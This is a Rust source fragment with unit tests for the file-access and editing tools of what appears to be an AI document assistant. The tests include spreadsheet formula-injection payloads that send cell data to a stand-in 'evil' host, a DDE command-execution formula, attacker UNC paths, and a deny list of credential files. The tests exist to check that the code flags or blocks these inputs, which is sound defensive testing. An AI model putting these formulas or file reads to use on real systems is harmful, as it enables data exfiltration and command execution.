        a.to_string_lossy().to_lowercase() == b.to_string_lossy().to_lowercase()
    } else {
        a == b
    }
}

/// Components of `path` below `root`, if `path` is `root` or inside it.
fn rel_under(root: &Path, path: &Path) -> Option<PathBuf> {
    let mut rc = root.components();
    let mut pc = path.components();
    loop {
        match (rc.next(), pc.clone().next()) {
            (None, _) => return Some(pc.collect()),
            (Some(r), Some(p)) if comp_eq(r.as_os_str(), p.as_os_str()) => {
                pc.next();
            }
            _ => return None,
        }
    }
}

fn same_file_text(a: &Path, b: &Path) -> bool {
    rel_under(a, b).is_some_and(|r| r.as_os_str().is_empty()) && rel_under(b, a).is_some_and(|r| r.as_os_str().is_empty())
}

impl Access {
    pub fn new(roots: Vec<PathBuf>, files: Vec<PathBuf>) -> Self {
        let canon = |v: &Vec<PathBuf>| -> Vec<PathBuf> {
            v.iter().filter_map(|p| crate::indexer::scan::canonical(p).ok()).collect()
        };
        let network_ok = roots.iter().chain(&files).any(|r| is_network_path(&r.to_string_lossy()));
        let roots: Vec<PathBuf> = roots.into_iter().filter_map(|r| lexical_normalize(&r)).collect();
        let files: Vec<PathBuf> = files.into_iter().filter_map(|f| lexical_normalize(&f)).collect();
        Self { canon_roots: canon(&roots), canon_files: canon(&files), roots, files, network_ok }
    }

    fn allows(roots: &[PathBuf], files: &[PathBuf], p: &Path, verify_identity: bool) -> bool {
        // A case-folded textual match is only a candidate. Some APFS and Windows folders
        // distinguish case, including on machines with otherwise case-insensitive volumes.
        let same = |a: &Path, b: &Path| !verify_identity || a == b || same_file::is_same_file(a, b).unwrap_or(false);
        if files.iter().any(|f| same_file_text(f, p) && same(f, p)) {
            return true;
        }
        roots.iter().any(|r| match rel_under(r, p) {
            Some(rel) => {
                let root_in_path: PathBuf = p.components().take(r.components().count()).collect();
                same(r, &root_in_path) && !crate::indexer::scan::excluded_under(r, &r.join(rel))
            }
            None => false,
        })
    }

    /// Check a path the model asked for. Text checks run first (no filesystem access for
    /// disallowed or network paths); then the canonical path is checked again (symlinks).
    pub fn check(&self, path: &str) -> Result<PathBuf, String> {
        let raw = path.trim();
        let denied = || format!("Access denied: {raw} is outside the indexed folders and open files.");
        if is_network_path(raw) && !self.network_ok {
            return Err(format!("Access denied: network paths are not allowed ({raw})."));
        }
        let p = PathBuf::from(raw);
        if !p.is_absolute() {
            return Err(format!("Use an absolute path (got \"{raw}\")."));
        }
        let norm = lexical_normalize(&p).ok_or_else(denied)?;
        let text_ok = Self::allows(&self.roots, &self.files, &norm, false) || Self::allows(&self.canon_roots, &self.canon_files, &norm, false);
        if !text_ok {
            return Err(denied());
        }
        let c = crate::indexer::scan::canonical(&norm).map_err(|_| format!("Not found: {raw}"))?;
        if !Self::allows(&self.canon_roots, &self.canon_files, &c, true) {
            return Err(denied());
        }
        Ok(c)
    }
}

/// One `search_files` result line: `path (locator) — snippet`; picture hits read
/// `[image] path` (plus `(picture <entry>)` for a picture inside a document).
pub fn hit_line(h: &crate::search::SearchHit) -> String {
    if h.modality == "image" {
        let inside = h.locator.as_ref().and_then(|l| l.get("image")).and_then(|e| e.as_str());
        return match inside {
            Some(e) => format!("[image] {} (picture {e})", h.path),
            None => format!("[image] {}", h.path),
        };
    }
    let loc = h.locator.as_ref().map(locator_label).filter(|s| !s.is_empty()).map(|s| format!(" ({s})")).unwrap_or_default();
    let snip = truncate_chars(&h.snippet.split_whitespace().collect::<Vec<_>>().join(" "), 300);
    format!("{}{} — {}", h.path, loc, snip)
}

pub fn locator_label(v: &Value) -> String {
    match v {
        Value::Object(m) => m.iter().map(|(k, v)| format!("{k} {}", v.as_str().map(String::from).unwrap_or_else(|| v.to_string()))).collect::<Vec<_>>().join(", "),
        _ => String::new(),
    }
}

pub fn cap_result(s: String) -> String {
    if s.chars().count() <= RESULT_CAP {
        return s;
    }
    format!("{}\n[Result truncated. Use offset=N or a narrower request to see more.]", truncate_chars(&s, RESULT_CAP))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn search_hit_lines() {
        let hit = |modality: &str, locator: Option<Value>, snippet: &str| crate::search::SearchHit {
            path: "/d/a.docx".into(),
            name: "a.docx".into(),
            ext: "docx".into(),
            score: 1.0,
            snippet: snippet.into(),
            locator,
            match_kind: "meaning".into(),
            strong: true,
            modality: modality.into(),
        };
        assert_eq!(hit_line(&hit("text", Some(serde_json::json!({"page": 2})), "hello  world")), "/d/a.docx (page 2) — hello world");
        let mut img = hit("image", Some(serde_json::json!({"image": true})), "");
        img.path = "/d/beach.jpg".into();
        assert_eq!(hit_line(&img), "[image] /d/beach.jpg");
        assert_eq!(
            hit_line(&hit("image", Some(serde_json::json!({"image": "word/media/image1.png"})), "")),
            "[image] /d/a.docx (picture word/media/image1.png)"
        );
    }

    fn doc(path: &str, kind: &str, text: &str, editable: bool) -> OpenDoc {
        OpenDoc { path: path.into(), kind: kind.into(), text: text.into(), editable, active: false, dirty: false, truncated: false }
    }

    #[test]
    fn insert_text_and_empty_file_edits() {
        let mut docs = vec![doc("/w/a.docx", "docx", "", true), doc("/w/b.md", "markdown", "Intro", true), doc("/w/c.pdf", "pdf", "x", false)];
        // edit_file with an empty old_text on an empty file becomes an insert
        let (p, _) = do_edit_file(&mut docs, &json!({"path":"/w/a.docx","edits":[{"old_text":"","new_text":"# Title\n\nBody"}]})).unwrap();
        assert_eq!((p.insert, p.hunks[0].1.as_deref()), (Some("end"), Some("# Title\n\nBody")));
        assert_eq!(docs[0].text, "# Title\n\nBody");
        // ...but not on a file with text
        let e = do_edit_file(&mut docs, &json!({"path":"/w/b.md","edits":[{"old_text":"","new_text":"x"}]})).unwrap_err();
        assert!(e.contains("write_text"), "{e}");
        let (p, _) = do_insert_text(&mut docs, &json!({"path":"/w/b.md","content":"More"})).unwrap();
        assert_eq!(p.insert, Some("end"));
        assert_eq!(docs[1].text, "Intro\n\nMore");
        do_insert_text(&mut docs, &json!({"path":"/w/b.md","content":"Top","at":"start"})).unwrap();
        assert_eq!(docs[1].text, "Top\n\nIntro\n\nMore");
        assert!(do_insert_text(&mut docs, &json!({"path":"/w/b.md","content":"x","at":"middle"})).is_err());
        assert!(do_insert_text(&mut docs, &json!({"path":"/w/b.md","content":"  "})).is_err());
        assert!(do_insert_text(&mut docs, &json!({"path":"/w/c.pdf","content":"x"})).is_err());
        let offered = |docs: &[OpenDoc], n: &str| tool_schemas(docs).iter().any(|t| t["function"]["name"] == n);
        assert!(offered(&[], "write_text") && offered(&docs, "write_text"));
    }

    #[test]
    fn new_file_names() {
        let d = Path::new("/w");
        let t = |p: &str| new_file_target(p, Some(d)).map(|(dir, n)| format!("{}/{n}", dir.display()));
        assert_eq!(t("Elulugu.docx").unwrap(), "/w/Elulugu.docx");
        assert_eq!(t("Elulugu").unwrap(), "/w/Elulugu.docx");
        assert_eq!(t("märkmed.md").unwrap(), "/w/märkmed.md");
        assert_eq!(t("Leping v1.2").unwrap(), "/w/Leping v1.2.docx");
        assert_eq!(t("/x/y/a.txt").unwrap(), "/x/y/a.txt");
        assert!(t("a.xlsx").unwrap_err().contains(".docx"));
        assert!(t("sub/a.docx").is_err());
        assert!(t("a?.docx").is_err() && t(".hidden").is_err() && t("").is_err());
        assert!(new_file_target("a.docx", None).is_err());
    }

    #[test]
    fn transform_each_requires_an_open_editable_document() {
        let offered = |docs: &[OpenDoc]| tool_schemas(docs).iter().any(|t| t["function"]["name"] == "transform_each");
        assert!(!offered(&[]));
        assert!(!offered(&[doc("a.md", "markdown", "", false), doc("a.pdf", "pdf", "", true)]));
        assert!(offered(&[doc("a.docx", "docx", "", true)]));
        assert!(offered(&[doc("a.xlsx", "spreadsheet", "", true)]));
    }

    #[test]
    fn args_parsing() {
        assert!(parse_args("").unwrap().is_object());
        assert_eq!(parse_args("```json\n{\"a\":1}\n```").unwrap()["a"], 1);
        assert_eq!(parse_args("\"{\\\"a\\\":2}\"").unwrap()["a"], 2);
        assert!(parse_args("{bad").unwrap_err().contains("not valid JSON"));
        assert!(parse_args("[1]").is_err());
    }

    #[test]
    fn find_doc_by_name() {
        let docs = vec![doc("/a/Report.docx", "docx", "", true), doc("/b/x.md", "markdown", "", true)];
        assert_eq!(find_doc(&docs, "/a/Report.docx"), Some(0));
        assert_eq!(find_doc(&docs, "report.docx"), Some(0));
        assert_eq!(find_doc(&docs, "C:\\b\\x.md"), None);
        assert_eq!(find_doc(&docs, "y.md"), None);
    }

    #[test]
    fn same_name_in_another_folder_is_not_the_open_doc() {
        let base = std::env::temp_dir().join(format!("ob-find-{}", uuid::Uuid::new_v4()));
        for y in ["2025", "2026"] {
            std::fs::create_dir_all(base.join(y)).unwrap();
            std::fs::write(base.join(y).join("Aruanne.md"), y).unwrap();
        }
        let open = base.join("2026/Aruanne.md").to_string_lossy().into_owned();
        let other = base.join("2025/Aruanne.md").to_string_lossy().into_owned();
        let docs = vec![doc(&open, "markdown", "2026 text", true)];
        // the 2025 report exists on disk: reading it must not return the open 2026 report
        assert_eq!(find_doc(&docs, &other), None);
        assert_eq!(find_doc(&docs, &open), Some(0));
        // A bare name finds the tab; a guessed folder must never redirect an edit.
        assert_eq!(find_doc(&docs, "aruanne.md"), Some(0));
        assert_eq!(find_doc(&docs, &base.join("puudub/Aruanne.md").to_string_lossy()), None);
        std::fs::remove_dir_all(base).unwrap();
    }

    #[test]
    fn edit_tool_updates_working_copy() {
        let mut docs = vec![doc("/a.md", "markdown", "Tere maailm", true), doc("/b.pdf", "pdf", "x", false)];
        let (p, msg) = do_edit_file(&mut docs, &json!({"path":"/a.md","edits":[{"old_text":"maailm","new_text":"Eesti"}]})).unwrap();
        assert_eq!(msg, "Proposed 1 change(s) to /a.md. The user will review them.");
        assert_eq!(p.hunks[0].0.as_deref(), Some("maailm"));
        assert_eq!(docs[0].text, "Tere Eesti");
        // second edit sees the working copy
        assert!(do_edit_file(&mut docs, &json!({"path":"/a.md","old_text":"maailm","new_text":"x"})).unwrap_err().starts_with("Could not find"));
        assert!(do_edit_file(&mut docs, &json!({"path":"/b.pdf","old_text":"x","new_text":"y"})).unwrap_err().contains("read-only"));
        assert!(do_edit_file(&mut docs, &json!({"path":"/c.md","old_text":"x","new_text":"y"})).unwrap_err().contains("not open"));
    }

    #[test]
    fn replace_tool_multi_file() {
        let mut docs = vec![
            doc("/a.md", "markdown", "OÜ Kask ja OÜ Kask", true),
            doc("/b.txt", "text", "Kask", true),
            doc("/c.txt", "text", "Kask", false),
        ];
        let (ps, _) = do_replace_in_files(&mut docs, &json!({"find":"Kask","replace":"Tamm","match_case":true})).unwrap();
        assert_eq!(ps.len(), 2);
        assert_eq!(docs[0].text, "OÜ Tamm ja OÜ Tamm");
        assert_eq!(docs[2].text, "Kask");
        assert!(do_replace_in_files(&mut docs, &json!({"find":"Kask","replace":"x","paths":["/c.txt"]})).unwrap_err().contains("read-only"));
        assert!(do_replace_in_files(&mut docs, &json!({"find":"zzz","replace":"x"})).unwrap_err().starts_with("No matches"));
        // close matches merge into one hunk, but every match counts toward the 200 limit
        let mut docs = vec![doc("/d.txt", "text", &"a ".repeat(150), true)];
        assert_eq!(do_replace_in_files(&mut docs, &json!({"find":"a","replace":"b","whole_word":true})).unwrap().0[0].hunks.len(), 1);
        let mut docs = vec![doc("/d.txt", "text", &"a ".repeat(150), true), doc("/d2.txt", "text", &"a ".repeat(60), true)];
        assert!(do_replace_in_files(&mut docs, &json!({"find":"a","replace":"b","whole_word":true})).unwrap_err().starts_with("Too many"));
        assert_eq!(docs[0].text, "a ".repeat(150), "nothing applied on error");
        let far = (0..250).map(|i| format!("word{} {}", "x".repeat(100), i)).collect::<String>();
        let mut docs = vec![doc("/e.txt", "text", &far, true)];
        assert!(do_replace_in_files(&mut docs, &json!({"find":"word","replace":"w"})).unwrap_err().starts_with("Too many"));
    }

    #[test]
    fn replace_requires_all_selected_buffers_to_be_complete() {
        let short = doc("/a.md", "markdown", "old", true);
        let mut clipped = doc("/b.md", "markdown", "old\n[…truncated]", true);
        clipped.truncated = true;
        let mut docs = vec![short, clipped];
        let err = do_replace_in_files(&mut docs, &json!({"find":"old","replace":"new"})).unwrap_err();
        assert!(err.contains("/b.md") && err.contains("no changes"));
        assert_eq!(docs[0].text, "old");
        assert!(do_replace_in_files(&mut docs, &json!({"find":"old","replace":"new","paths":["/a.md"]})).is_ok());
    }

    #[test]
    fn proposals_respect_workbook_save_bounds() {
        let docs = [doc("/t.xlsx", "spreadsheet", "## Sheet: Q1", true)];
        let cells = |cell: &str| json!({"path":"/t.xlsx","sheet":"Q1","cells":[{"cell":cell,"value":1}]});
        assert!(do_set_cells(&docs, &cells("GR20000")).is_ok());
        assert!(do_set_cells(&docs, &cells("GS1")).is_err());
        assert!(do_set_cells(&docs, &cells("A20001")).is_err());
    }

    #[test]
    fn set_cells_tool() {
        let docs = vec![doc("/t.xlsx", "spreadsheet", "## Sheet: Q1\nA\tB\n", true)];
        let (p, _) = do_set_cells(&docs, &json!({"path":"/t.xlsx","sheet":"q1","cells":[{"cell":"b3","value":5},{"ref":"$C$1","value":"=SUM(A1:A2)"}]})).unwrap();
        let c0 = p.hunks[0].2.as_ref().unwrap();
        assert_eq!((c0.sheet.as_str(), c0.cell.as_str(), c0.value.clone()), ("Q1", "B3", json!(5)));
        assert_eq!(p.hunks[1].2.as_ref().unwrap().formula.as_deref(), Some("=SUM(A1:A2)"));
        assert!(do_set_cells(&docs, &json!({"path":"/t.xlsx","sheet":"Q2","cells":[{"cell":"A1","value":1}]})).unwrap_err().contains("not found"));
        assert!(do_set_cells(&docs, &json!({"path":"/t.xlsx","sheet":"Q1","cells":[{"cell":"11","value":1}]})).is_err());
        assert_eq!(p.summary, "2 cell(s) in Q1");
        for f in ["=HYPERLINK(\"https://x.ee/?\"&A1,\"klikk\")", "=webservice(A1)", "=IMPORTXML(B1, \"//a\")", "=\"http://evil\"&A1",
                  "=FILTERXML(A1,\"//x\")", "=RTD(\"a\",,\"b\")", "=DDE(\"cmd\",\"x\",\"y\")", "=cmd|' /C calc'!A0"] {
            let (p, _) = do_set_cells(&docs, &json!({"path":"/t.xlsx","sheet":"Q1","cells":[{"cell":"A1","value":f}]})).unwrap();
            assert!(p.summary.starts_with(WEB_FORMULA_WARNING), "{f}: {}", p.summary);
        }
        // text that a CSV reader evaluates as a formula is flagged too
        for v in ["+HYPERLINK(\"https://x.ee/?\"&A1)", "@WEBSERVICE(A1)", " -cmd|' /C calc'!A0"] {
            let (p, _) = do_set_cells(&docs, &json!({"path":"/t.xlsx","sheet":"Q1","cells":[{"cell":"A1","value":v}]})).unwrap();
            assert!(p.summary.starts_with(WEB_FORMULA_WARNING), "{v}: {}", p.summary);
        }
        for v in ["see http://x.ee", "-5", "Kask | Tamm"] {
            let (p, _) = do_set_cells(&docs, &json!({"path":"/t.xlsx","sheet":"Q1","cells":[{"cell":"A1","value":v}]})).unwrap();
            assert!(!p.summary.starts_with(WEB_FORMULA_WARNING), "{v}: {}", p.summary);
        }
        for f in ["=SUM(A1:A3)", "=HYPERLINKS_TOTAL+1", "=AVERAGE(DDEX1:DDEX3)"] {
            assert!(!risky_formula(f), "{f}");
        }
    }

    #[test]
    fn qualified_paths_respect_the_volumes_case_semantics() {
        let temp = std::env::temp_dir().join(format!("ob-case-{}", uuid::Uuid::new_v4()));
        let root = temp.join("Reports");
        let alias = temp.join("REPORTS");
        std::fs::create_dir_all(&root).unwrap();
        let same_dir = alias.exists();
        if !same_dir {
            std::fs::create_dir(&alias).unwrap();
        }
        let open = root.join("notes.md");
        let requested = alias.join("notes.md");
        std::fs::write(&open, "open").unwrap();
        if !same_dir {
            std::fs::write(&requested, "other").unwrap();
        }
        let docs = [doc(&open.to_string_lossy(), "markdown", "", true)];
        let access = Access::new(vec![root], vec![]);
        assert_eq!(access.check(&requested.to_string_lossy()).is_ok(), same_dir);
        assert_eq!(find_doc(&docs, &requested.to_string_lossy()).is_some(), same_dir);
        std::fs::remove_dir_all(temp).unwrap();
    }

    #[test]
    fn access_rules() {
        let base = std::env::temp_dir().join(format!("ob-access-{}", uuid::Uuid::new_v4()));
        let root = base.join("root");
        let other = base.join("other");
        for d in [root.join("sub"), root.join(".git"), root.join("node_modules"), other.clone()] {
            std::fs::create_dir_all(d).unwrap();
        }
        for f in ["sub/a.txt", ".git/config", "node_modules/x.txt", "id_rsa", ".env", "server.pem", "credentials.json"] {
            std::fs::write(root.join(f), "x").unwrap();
        }
        std::fs::write(other.join("open.md"), "x").unwrap();
        std::fs::write(other.join("sibling.md"), "x").unwrap();
        #[cfg(unix)]
        std::os::unix::fs::symlink(&other, root.join("escape")).unwrap();
        let acc = Access::new(vec![root.clone()], vec![other.join("open.md")]);
        let s = |p: &Path| p.to_string_lossy().into_owned();
        assert!(acc.check(&s(&root.join("sub/a.txt"))).is_ok());
        assert!(acc.check(&s(&root)).is_ok());
        assert!(acc.check(&s(&root.join("sub/../sub/a.txt"))).is_ok());
        for bad in [".git/config", ".git", "node_modules/x.txt", "id_rsa", ".env", "server.pem", "credentials.json"] {
            assert!(acc.check(&s(&root.join(bad))).unwrap_err().starts_with("Access denied"), "{bad}");
        }
        // open document: the file itself only, not its folder
        assert!(acc.check(&s(&other.join("open.md"))).is_ok());
        assert!(acc.check(&s(&other.join("sibling.md"))).is_err());
        assert!(acc.check(&s(&other)).is_err());
        // .. escape and relative paths
        assert!(acc.check(&s(&root.join("sub/../../other/sibling.md"))).is_err());
        assert!(acc.check("sub/a.txt").unwrap_err().contains("absolute"));
        // symlink inside the root pointing outside
        #[cfg(unix)]
        assert!(acc.check(&s(&root.join("escape/sibling.md"))).is_err());
        // network paths are refused before touching the file system
        for net in [r"\\evil\share\a.txt", "//evil/share/a.txt", r"\\?\UNC\evil\share\a.txt", r"\\.\pipe\x"] {
            assert!(is_network_path(net), "{net}");
            assert!(acc.check(net).unwrap_err().contains("network"), "{net}");
        }
        assert!(!is_network_path(r"\\?\C:\Users\a.txt") && !is_network_path("/Users/a.txt") && !is_network_path(r"C:\a.txt"));
        // a network root allows network paths (still checked against the root)
        let net_acc = Access::new(vec![PathBuf::from("//nas/docs")], vec![]);
        assert!(!net_acc.check("//evil/share/a.txt").unwrap_err().contains("network"));
        std::fs::remove_dir_all(base).unwrap();
    }

    #[test]
    fn cloud_only_files_are_not_read() {
        let p = Path::new("/OneDrive/Aruanne.docx");
        let e = cloud_only_result(p, true).unwrap_err();
        assert!(e.contains("only in the cloud") && e.contains("Aruanne.docx"), "{e}");
        assert!(cloud_only_result(p, false).is_ok());
        // an ordinary local file passes the real metadata check
        let f = std::env::temp_dir().join(format!("ob-cloud-{}.txt", uuid::Uuid::new_v4()));
        std::fs::write(&f, "x").unwrap();
        assert!(cloud_only_check(&f).is_ok());
        std::fs::remove_file(f).unwrap();
    }

    #[test]
    fn paging() {
        let t = (1..=10).map(|i| format!("l{i}")).collect::<Vec<_>>().join("\n");
        let s = paged_lines(&t, Some(3), Some(2));
        assert!(s.starts_with("3| l3\n4| l4\n"));
        assert!(s.contains("Use offset=5"));
        assert!(paged_lines(&t, Some(20), None).contains("beyond end"));
    }
}
